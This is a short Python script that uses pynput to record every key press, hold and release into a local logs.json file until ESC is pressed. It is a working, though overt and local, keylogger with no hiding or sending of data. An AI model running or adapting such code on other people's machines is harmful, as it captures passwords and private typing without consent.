from pynput import keyboard
import json

key_list = []
x = False

def update_json_file(key_list):
    with open("logs.json", "w", encoding="utf-8") as file:
        json.dump(key_list, file)

def on_press(key):
    global x, key_list

    try:
        k = key.char
    except:
        k = str(key)

    if x == False:
        key_list.append({"Pressed": k})
        x = True
    else:
        key_list.append({"Held": k})

    update_json_file(key_list)

def on_release(key):
    global x, key_list

    try:
        k = key.char
    except:
        k = str(key)

    key_list.append({"Released": k})

    if x == True:
        x = False

    update_json_file(key_list)

    # Stop with ESC
    if key == keyboard.Key.esc:
        print("Stopped")
        return False

print("[+] Running... Press ESC to stop")

with keyboard.Listener(
    on_press=on_press,
    on_release=on_release
) as listener:
    listener.join()
